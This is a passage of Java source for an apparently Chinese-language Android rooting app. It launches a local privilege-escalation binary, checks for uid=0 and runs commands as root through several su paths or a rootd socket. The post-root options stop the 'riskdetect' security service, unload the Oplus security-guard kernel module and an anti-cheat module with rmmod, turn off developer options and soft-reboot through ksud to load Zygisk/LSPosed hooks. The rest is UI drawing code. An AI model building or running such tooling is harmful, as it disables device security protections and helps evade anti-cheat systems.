                                    "ls -l /data/local/tmp/rootd.sock 2>&1; "
                                    + "/data/local/tmp/timer_capfirst3 su -c 'id' 2>&1"},
                                    baseEnv, "/");
                            append("[*] rootd: " + rd.replace("__EXIT__", "").trim());
                        } catch (Throwable t) {
                            append("[!] rootd 探测失败: " + t);
                        }
                    }
                    ok = id.contains("uid=0") || timerVerify;
                    if (ok)
                        applyPostRootOptions(baseEnv);
                    if (ok && !managerOpened) {
                        append("[*] 提权成功，正在打开管理器…");
                        try {
                            final Intent mi2 = getPackageManager()
                                    .getLaunchIntentForPackage(managerPkg);
                            if (mi2 != null) {
                                mi2.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                                ui.post(new Runnable() {
                                    @Override public void run() { startActivity(mi2); }
                                });
                            } else {
                                launchManagerByShell(managerPkg, baseEnv);
                            }
                        } catch (Throwable ignored) {
                            launchManagerByShell(managerPkg, baseEnv);
                        }
                    }
                } catch (Throwable t) {
                    append("[-] 异常: " + t);
                } finally {
                    if (marked) {
                        prefs.edit().putString("last_result", ok ? "success" : "fail").apply();
                    }
                    snapshotRunLogs();
                    final boolean success = ok;
                    final boolean shzOk = Shz.ready();
                    ui.post(new Runnable() {
                        @Override public void run() {
                            running = false;
                            busy.setVisibility(View.GONE);
                            runBtn.setEnabled(true);
                            checkBtn.setEnabled(true);
                            permBtn.setEnabled(true);
                            runBtn.setAlpha(1f);
                            if (success) {
                                setStatus(CHIP_GREEN, "提权成功");
                                if (shzOk)
                                    setChip(shizukuChip, Shz.channelName() + " 已授权", CHIP_GREEN);
                                setChip(managerChip, managerLabel + " 已安装", CHIP_GREEN);
                                Toast.makeText(MainActivity.this,
                                        "ROOT 成功，仅当前开机有效", Toast.LENGTH_LONG).show();
                                append("[+] ROOT 成功。重启后需要重新执行。");
                            } else {
                                setStatus(CHIP_RED, "提权失败");
                                append("[-] 未检测到 root。请重启手机后再试；重启后 App 会自动建议切换另一个漏洞选项（如有）。");
                            }
                        }
                    });
                }
            }
        }).start();
    }

    /** 在 actionCard 里加一个“提权成功后…”复选框，状态存 SharedPreferences。 */
    private CheckBox addOptionCheck(LinearLayout parent, String text,
                                    final String key, boolean def) {
        CheckBox cb = new CheckBox(this);
        cb.setText(text);
        cb.setTextSize(10.5f);
        cb.setTextColor(MUTED);
        cb.setChecked(prefs.getBoolean(key, def));
        cb.setButtonTintList(new ColorStateList(
                new int[][]{new int[]{android.R.attr.state_checked}, new int[]{}},
                new int[]{ACCENT, 0xFF5F7C95}));
        cb.setOnCheckedChangeListener(new CompoundButton.OnCheckedChangeListener() {
            @Override public void onCheckedChanged(CompoundButton buttonView, boolean isChecked) {
                prefs.edit().putBoolean(key, isChecked).apply();
            }
        });
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(2);
        parent.addView(cb, lp);
        return cb;
    }

    /** 以 root 执行一条命令：依次尝试各 su 路径，最后试 rootd 通道。 */
    private String runRootCmd(String[] baseEnv, String cmd) {
        String q = cmd.replace("'", "'\\''");
        String script = "for su in /system/bin/su /data/local/tmp/su /debug_ramdisk/su "
                + "/data/adb/ksu/bin/su /data/adb/sevenk/bin/su; do "
                + "if [ -x \"$su\" ]; then echo \"$su\"; \"$su\" -c '" + q + "' 2>&1; exit 0; fi; done; "
                + "if [ -x /data/local/tmp/timer_capfirst3 ] && [ -S /data/local/tmp/rootd.sock ]; then "
                + "echo rootd; /data/local/tmp/timer_capfirst3 su -c '" + q + "' 2>&1; exit 0; fi; "
                + "echo NO_SU_BINARY";
        try {
            return Shz.exec(new String[]{"/system/bin/sh", "-c", script}, baseEnv, "/")
                    .replace("__EXIT__", "").trim();
        } catch (Throwable t) {
            return "ERR " + t;
        }
    }

    /** 提权成功后按“越狱后处理”开关执行（先做、再回读验证）。 */
    private void applyPostRootOptions(String[] baseEnv) {
        if (prefs.getBoolean("auto_disable_devopts", false)) {
            append("[*] 关闭开发者选项…");
            String out;
            try {
                out = Shz.exec(new String[]{"/system/bin/sh", "-c",
                        "settings put global development_settings_enabled 0 2>&1; "
                        + "echo -n 'devopts='; settings get global development_settings_enabled"},
                        baseEnv, "/").replace("__EXIT__", "").trim();
            } catch (Throwable t) {
                out = "ERR " + t;
            }
            append(out);
            if (out.contains("devopts=0"))
                append("[+] 开发者选项已关闭");
            else
                append("[!] 关闭开发者选项失败（可稍后在系统设置里手动关闭）");
        }
        if (prefs.getBoolean("post_antiroot", false)) {
            append("[*] 禁用安全弹窗（stop riskdetect）…");
            String r = runRootCmd(baseEnv, "stop riskdetect 2>&1 | head -3");
            String chk = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "getprop init.svc.riskdetect 2>/dev/null"}, baseEnv, "/")
                    .replace("__EXIT__", "").trim();
            append("[*] stop riskdetect: " + (r.length() == 0 ? "(无输出)" : r)
                    + " · init.svc.riskdetect=" + chk);
            if (chk.contains("stopped"))
                append("[+] 安全弹窗已禁用");
            else
                append("[!] 安全弹窗仍可能生效");
        }
        if (prefs.getBoolean("post_unload", false)) {
            append("[*] 卸载安全守护模块（rmmod oplus_secure_guard_new）…");
            String r = runRootCmd(baseEnv, "rmmod oplus_secure_guard_new 2>&1");
            String chk = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "ls /sys/module 2>/dev/null | grep -x oplus_secure_guard_new"}, baseEnv, "/")
                    .replace("__EXIT__", "").trim();
            if (chk.length() == 0)
                append("[+] 安全守护模块已卸载");
            else
                append("[!] 安全守护模块仍在: " + r.trim());
        }
        if (prefs.getBoolean("post_anticheat", false)) {
            append("[*] 卸载反作弊模块（rmmod inte）…");
            String r = runRootCmd(baseEnv, "rmmod inte 2>&1");
            String chk = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "grep '^inte ' /proc/modules"}, baseEnv, "/")
                    .replace("__EXIT__", "").trim();
            if (chk.length() == 0)
                append("[+] 反作弊模块已卸载");
            else
                append("[!] 反作弊模块仍在: " + r.trim());
        }
        if (prefs.getBoolean("post_reboot", false)) {
            append("[*] 软重启（ksud soft-reboot，让 Zygisk / LSPosed 模块挂上）…");
            String cmd = "for K in /data/adb/ksud /data/adb/ksu/bin/ksud; do "
                    + "[ -x \"$K\" ] || continue; \"$K\" soft-reboot 2>&1; "
                    + "rc=$?; [ $rc -eq 0 ] && exit 0; done; "
                    + "P=$(pm path " + managerPkg + " 2>/dev/null "
                    + "| sed 's/package://' | xargs dirname 2>/dev/null); "
                    + "for f in \"$P/lib/arm64/libksud.so\" \"$P/lib/arm64/librgslxhhgys.so\"; do "
                    + "[ -x \"$f\" ] || continue; \"$f\" soft-reboot 2>&1; "
                    + "rc=$?; [ $rc -eq 0 ] && exit 0; done; "
                    + "echo NO_KSUD_SOFT_REBOOT";
            String r = runRootCmd(baseEnv, cmd);
            append("[*] soft-reboot: " + (r.trim().length() == 0 ? "(无输出)" : r.trim()));
            if (r.contains("NO_KSUD_SOFT_REBOOT"))
                append("[!] 未找到支持 soft-reboot 的 ksud，跳过软重启");
            else
                append("[*] 已发出软重启请求（界面会重启一次）");
        }
    }

    /** Decorative app badge drawn without resources. */
    private android.graphics.Bitmap loadAssetBitmap(String name) {
        java.io.InputStream in = null;
        try {
            in = getAssets().open(name);
            return android.graphics.BitmapFactory.decodeStream(in);
        } catch (Throwable t) {
            return null;
        } finally {
            if (in != null) try { in.close(); } catch (Throwable ignored) {}
        }
    }

    /** 圆形头像。 */
    private static final class AvatarView extends View {
        private final android.graphics.Bitmap bmp;
        private final RectF dst = new RectF();
        private final android.graphics.Path clip = new android.graphics.Path();
        private final android.graphics.Rect src = new android.graphics.Rect();
        private final Paint p = new Paint(Paint.ANTI_ALIAS_FLAG
                | Paint.FILTER_BITMAP_FLAG);

        AvatarView(Activity a, android.graphics.Bitmap b) { super(a); bmp = b; }

        @Override protected void onDraw(Canvas c) {
            float w = getWidth(), h = getHeight();
            clip.reset();
            clip.addCircle(w * 0.5f, h * 0.5f, Math.min(w, h) * 0.5f,
                    android.graphics.Path.Direction.CW);
            c.save();
            c.clipPath(clip);
            dst.set(0, 0, w, h);
            src.set(0, 0, bmp.getWidth(), bmp.getHeight());
            c.drawBitmap(bmp, src, dst, p);
            c.restore();
        }
    }

    /** 底部 Tab 图标：0 = 提权（盾牌）· 1 = 关于（信息圈）。 */
    private static final class TabIconView extends View {
        private final Paint p = new Paint(Paint.ANTI_ALIAS_FLAG);
        private final int kind;
        private int tint = 0xFF8FA9BF;

        TabIconView(Activity a, int kind) { super(a); this.kind = kind; }

        void setTint(int c) { tint = c; invalidate(); }

        @Override protected void onDraw(Canvas c) {
            float w = getWidth(), h = getHeight();
            float cx = w * 0.5f, cy = h * 0.5f;
            float r = Math.min(w, h) * 0.5f;
            p.setColor(tint);
            p.setStyle(Paint.Style.FILL);
            if (kind == 0) {
                android.graphics.Path pth = new android.graphics.Path();
                pth.moveTo(cx, cy - r * 0.94f);
                pth.lineTo(cx + r * 0.80f, cy - r * 0.56f);
                pth.lineTo(cx + r * 0.80f, cy + r * 0.10f);
                pth.cubicTo(cx + r * 0.80f, cy + r * 0.60f, cx + r * 0.34f,
                        cy + r * 0.92f, cx, cy + r * 0.98f);
                pth.cubicTo(cx - r * 0.34f, cy + r * 0.92f, cx - r * 0.80f,
                        cy + r * 0.60f, cx - r * 0.80f, cy + r * 0.10f);
                pth.lineTo(cx - r * 0.80f, cy - r * 0.56f);
                pth.close();
                c.drawPath(pth, p);
            } else if (kind == 2) {
                /* 设置：齿轮（内圆 + 8 个齿） */
                p.setStyle(Paint.Style.STROKE);
                p.setStrokeWidth(Math.max(1.5f, r * 0.16f));
                c.drawCircle(cx, cy, r * 0.42f, p);
                p.setStrokeCap(Paint.Cap.ROUND);
                for (int i = 0; i < 8; i++) {
                    double a = Math.PI / 4.0 * i;
                    float x1 = cx + (float) Math.cos(a) * r * 0.62f;
                    float y1 = cy + (float) Math.sin(a) * r * 0.62f;
                    float x2 = cx + (float) Math.cos(a) * r * 0.96f;
                    float y2 = cy + (float) Math.sin(a) * r * 0.96f;
                    c.drawLine(x1, y1, x2, y2, p);
                }
            } else {
                p.setStyle(Paint.Style.STROKE);
                p.setStrokeWidth(Math.max(1.6f, r * 0.17f));
                c.drawCircle(cx, cy, r * 0.82f, p);
                p.setStyle(Paint.Style.FILL);
                c.drawCircle(cx, cy - r * 0.36f, r * 0.13f, p);
                p.setStrokeWidth(Math.max(1.6f, r * 0.20f));
                p.setStrokeCap(Paint.Cap.ROUND);
                c.drawLine(cx, cy - r * 0.06f, cx, cy + r * 0.42f, p);
            }
        }
    }

    private static final class BadgeView extends View {
        private final Paint p = new Paint(Paint.ANTI_ALIAS_FLAG);

        BadgeView(Activity a) { super(a); }

        @Override protected void onDraw(Canvas c) {
            float w = getWidth(), h = getHeight();
            RectF r = new RectF(0, 0, w, h);
            float radius = w * 0.30f;
            android.graphics.Path clip = new android.graphics.Path();
            clip.addRoundRect(r, radius, radius, android.graphics.Path.Direction.CW);
            c.save();
            c.clipPath(clip);
            p.setShader(new LinearGradient(0, 0, w, h,
                    0xFF0EA5E9, 0xFF14B8A6, Shader.TileMode.CLAMP));
            c.drawRoundRect(r, radius, radius, p);
            p.setShader(null);
            p.setColor(0x33FFFFFF);
            c.drawCircle(w * 0.82f, h * 0.18f, w * 0.34f, p);
            c.restore();
            p.setColor(0xFFF4FBFF);
            // lock body
            RectF body = new RectF(w * 0.28f, h * 0.47f, w * 0.72f, h * 0.80f);
            c.drawRoundRect(body, w * 0.07f, w * 0.07f, p);
            // shackle
            p.setStyle(Paint.Style.STROKE);
            p.setStrokeWidth(w * 0.075f);
            RectF arc = new RectF(w * 0.34f, h * 0.23f, w * 0.66f, h * 0.57f);
            c.drawArc(arc, 180, 180, false, p);
            c.drawLine(w * 0.34f, h * 0.40f, w * 0.34f, h * 0.50f, p);
            c.drawLine(w * 0.66f, h * 0.40f, w * 0.66f, h * 0.50f, p);
            p.setStyle(Paint.Style.FILL);
            p.setColor(0xFF0B4A68);
            c.drawCircle(w * 0.50f, h * 0.61f, w * 0.055f, p);
            c.drawRoundRect(new RectF(w * 0.47f, h * 0.64f, w * 0.53f, h * 0.72f),
                    w * 0.02f, w * 0.02f, p);
        }
    }
}
